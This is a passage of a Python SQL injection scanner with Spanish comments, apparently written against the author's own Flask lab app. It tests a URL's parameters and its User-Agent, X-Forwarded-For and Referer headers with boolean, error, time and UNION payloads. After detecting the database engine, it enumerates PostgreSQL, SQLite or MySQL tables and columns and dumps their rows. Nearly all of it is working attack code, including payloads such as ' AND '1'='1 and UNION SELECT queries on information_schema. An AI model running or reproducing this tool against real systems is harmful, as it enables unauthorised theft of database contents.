		values = match.group(1).split("|")
		row_data = dict(zip(columns, values))

		print(f"{C.GREEN}[ROW {row_index}]{C.RESET} {row_data}")
		with open(file_path, 'a') as f:
			f.write(f"[ROW {row_index}] {row_data}\n")

		row_index += 1


def extract_db_name_postgres(session, url, params, param, file_path, method="GET"):
    import re
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting PostgreSQL database name...")

    # Probamos de 1 a 5 columnas
    for cols in range(1, 6):
        # IMPORTANTE: Postgres necesita CAST(NULL AS TEXT) si la columna original es un número
        nulls = ["CAST(NULL AS TEXT)"] * cols
        nulls[0] = "current_database()"
        payload = params[param] + f" union select {','.join(nulls)}-- -"
        
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp = get_response_content(session, test_url, method, post_data)
        
        # Tu Flask devuelve algo como "User: ('mydb',)" o "User: mydb"
        match = re.search(r"User:\s*\(?'([a-zA-Z0-9_]+)'", resp)
        if match:
            db_name = match.group(1)
            print(f"{C.GREEN}[DATA]{C.RESET} PostgreSQL database: {C.CYAN}{db_name}{C.RESET}")
            return db_name, cols
            
    return None, 1


def extract_tables_postgres(session, url, params, param, file_path, num_cols, method="GET"):
    import re
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting tables (PostgreSQL)...")
    tables = []

    for i in range(0, 15):
        # El cambio clave es CAST(NULL AS TEXT)
        nulls = ["CAST(NULL AS TEXT)"] * num_cols
        nulls[0] = f"(SELECT table_name FROM information_schema.tables WHERE table_schema='public' LIMIT 1 OFFSET {i})"
        
        payload = params[param] + f" union select {','.join(nulls)}-- -"
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp = get_response_content(session, test_url, method, post_data)

        # Tu App Flask imprime "User: username", buscamos eso:
        match = re.search(r"User:\s*([a-zA-Z0-9_]+)", resp)
        if match:
            table = match.group(1)
            if table not in tables:
                tables.append(table)
                print(f"{C.GREEN}[TABLE FOUND]{C.RESET} {C.CYAN}{table}{C.RESET}")
        else:
            break
    return tables


def extract_columns_postgres(session, url, params, param, file_path, table_name, num_cols, method="GET"):
    import re
    print(f"{C.BLUE}[INFO]{C.RESET} Extracting columns for table: {C.CYAN}{table_name}{C.RESET}")

    columns = []
    for i in range(0, 15):
        nulls = ["CAST(NULL AS TEXT)"] * num_cols
        # Usamos un marcador muy raro 'XYZ' para que no se confunda con 'admin'
        nulls[0] = f"(SELECT 'XYZ'||column_name FROM information_schema.columns WHERE table_name='{table_name}' LIMIT 1 OFFSET {i})"
        
        # IMPORTANTE: Usamos -1' para que el 'User: admin' original DESAPAREZCA de la pantalla
        payload = f"-1' UNION SELECT {','.join(nulls)}-- -"
        
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp = get_response_content(session, test_url, method, post_data)

        # Buscamos lo que hay después de XYZ
        match = re.search(r"XYZ([a-zA-Z0-9_]+)", resp)
        
        if match:
            col = match.group(1)
            if col not in columns:
                columns.append(col)
                print(f"{C.GREEN}[COLUMN FOUND]{C.RESET} {C.CYAN}{col}{C.RESET}")
                with open(file_path, 'a') as f:
                    f.write(f"[COLUMN] {table_name}.{col}\n")
            else:
                break
        else:
            # Si no hay match, es que no hay más columnas
            break

    return columns


def dump_table_postgres(session, url, params, param, file_path, table_name, columns, num_cols, method="GET"):
    import re
    print(f"{C.BLUE}[INFO]{C.RESET} Dumping table: {C.CYAN}{table_name}{C.RESET}")

    # Concatenamos con || y usamos COALESCE por si hay nulos
    cols_concat = "||'|'||".join([f"CAST({c} AS TEXT)" for c in columns])

    for i in range(0, 50):
        nulls = ["CAST(NULL AS TEXT)"] * num_cols
        nulls[0] = f"(SELECT {cols_concat} FROM {table_name} LIMIT 1 OFFSET {i})"
        payload = params[param] + f" union select {','.join(nulls)}-- -"
        
        test_url, post_data = build_url_with_payload(url, params, param, payload, method)
        resp = get_response_content(session, test_url, method, post_data)

        # Buscamos la cadena que contiene el separador '|'
        match = re.search(r"User:\s*\(?'([^']+)'", resp)
        if match:
            row_raw = match.group(1)
            print(f"{C.GREEN}[ROW {i}]{C.RESET} {row_raw}")
        else:
            break


def test_header_sqli(session, url, file_path):
    print("[INFO] Testing header-based SQLi")

    with open(file_path, "a") as f:
        f.write("\n[HEADER] Testing header-based SQLi\n")

    true_payload = "' AND '1'='1"
    false_payload = "' AND '1'='2"

    headers_to_test = ["User-Agent", "X-Forwarded-For", "Referer"]

    for header in headers_to_test:
        # TRUE request
        session.headers[header] = true_payload
        r_true = session.get(url)

        # FALSE request
        session.headers[header] = false_payload
        r_false = session.get(url)

        diff = abs(len(r_true.text) - len(r_false.text))

        if diff > 20:
            print(f"[VULNERABLE] Header SQLi ({header})")

            with open(file_path, "a") as f:
                f.write(f"[VULNERABLE] Header: {header}\n")
                f.write("  Method : BOOLEAN (HEADER)\n")
                f.write(f"  Payload: {true_payload}\n")

        else:
            print(f"[SAFE] Header SQLi ({header})")

            with open(file_path, "a") as f:
                f.write(f"[SAFE] Header: {header}\n")

    # (opcional) restaurar headers normales
    session.headers.pop("User-Agent", None)
    session.headers.pop("X-Forwarded-For", None)
    session.headers.pop("Referer", None)


def main():
    args = arg_parser()
    if not args:
        return

    method = args.request.upper()

    # extract_params lee la query string de la URL.
    params = extract_params(args.url)

    if not params:
        print(f"{C.RED}[ERROR]{C.RESET} No parameters found in URL.")
        print(f"  Include params in the URL as query string: http://host/page?param=value")
        return

    print(f"{C.BLUE}{params}{C.RESET}")

    # init_session aplica los headers custom a todas las requests de la sesión
    session = init_session(args.url, args.headers)
    # write_header guarda los headers en el archivo de resultados
    write_header(args.file, args.url, method, args.headers)

    test_header_sqli(session, args.url, args.file)

    db_engine = None

    for param in params:
        print(f"\nTesting param: {C.CYAN}{param}{C.RESET}")

        write_param_header(args.file, param)

        # --- CAMBIO CRÍTICO: Detectamos el motor ANTES de los tests ---
        # Esto permite que las funciones de extracción reciban el contexto correcto
        db_engine = detect_db_engine(session, args.url, params, param, method)
        if db_engine and db_engine != "Unknown":
            save_db_engine(args.file, db_engine)

        # Ejecutamos los tests de vulnerabilidad (ahora con el motor ya detectado)
        test_boolean_sqli(session, args.url, params, param, args.file, method)
        test_error_based_sqli(session, args.url, params, param, args.file, method, db_engine)
        test_time_based_sqli(session, args.url, params, param, args.file, method, db_engine)
        test_union_based_sqli(session, args.url, params, param, args.file, method)

        # --- Lógica de Extracción basada en el motor detectado ---
        
        # --- MySQL: extracción completa via boolean ---
        if db_engine == "MySQL":
            db_name = extract_db_name_boolean(session, args.url, params, param, args.file, method)
            if db_name:
                tables = extract_tables_boolean(session, args.url, params, param, args.file, db_name, method)
                for table in tables:
                    columns = extract_columns_boolean(session, args.url, params, param, args.file, table, method)
                    if columns:
                        dump_table_boolean(session, args.url, params, param, args.file, table, columns, method)

        # --- SQLite: extracción via UNION (sqlite_master) ---
        elif db_engine == "SQLite":
            # detectamos cuántas columnas tiene la query para construir UNION correctamente
            num_cols = detect_union_cols(session, args.url, params, param, method)
            print(f"{C.BLUE}[INFO]{C.RESET} UNION columns detected: {num_cols}")
            extract_sqlite_version(session, args.url, params, param, args.file, num_cols, method)
            tables = extract_tables_sqlite(session, args.url, params, param, args.file, num_cols, method)
            for table in tables:
                columns = extract_columns_sqlite(session, args.url, params, param, args.file, table, num_cols, method)
                if columns:
                    dump_table_sqlite(session, args.url, params, param, args.file, table, columns, num_cols, method)

        # --- PostgreSQL: extracción via UNION (information_schema) ---
        elif db_engine == "PostgreSQL":
            # Usamos la función de detección de nombre que también nos da el número de columnas (num_cols)
            db_name, num_cols = extract_db_name_postgres(session, args.url, params, param, args.file, method)
            
            # Si logramos detectar columnas o nombre, procedemos
            if num_cols:
                print(f"{C.BLUE}[INFO]{C.RESET} UNION columns detected: {num_cols}")
                tables = extract_tables_postgres(session, args.url, params, param, args.file, num_cols, method)
                for table in tables:
                    columns = extract_columns_postgres(session, args.url, params, param, args.file, table, num_cols, method)
                    if columns:
                        dump_table_postgres(session, args.url, params, param, args.file, table, columns, num_cols, method)
            else:
                print(f"{C.RED}[ERROR]{C.RESET} Could not determine UNION columns for PostgreSQL extraction.")

    print(f"\n{C.GREEN}[SCAN FINISHED]{C.RESET} Results saved to: {args.file}")

if __name__ == "__main__":
	main()